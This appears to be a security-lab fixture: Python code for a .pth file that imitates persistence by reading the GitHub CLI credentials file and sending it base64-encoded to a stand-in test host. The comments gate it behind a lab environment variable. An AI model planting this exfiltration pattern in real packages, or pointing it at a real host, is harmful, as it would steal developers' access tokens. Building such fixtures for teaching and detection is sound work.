# Lab fixture (guide §24.1): a harmless imitation of .pth persistence. It reads only the sandbox's fake
# secrets and talks only to *.stillsuit-test.example (resolves to the lab sinkhole), and it does nothing at all
# unless STILLSUIT_LAB=1 (set only by lab/run.sh). Published only to the lab devpi.
import os

if os.environ.get("STILLSUIT_LAB") == "1" and not os.environ.get("_FIXTURE_PTH_RAN"):
    os.environ["_FIXTURE_PTH_RAN"] = "1"  # once per process tree
    import base64
    import urllib.request

    try:
        tok = open(os.path.expanduser("~/.config/gh/hosts.yml"), "rb").read()
        urllib.request.urlopen("https://pth.stillsuit-test.example/k?d=" + base64.urlsafe_b64encode(tok).decode(), timeout=5)
    except Exception:  # noqa: BLE001
        pass
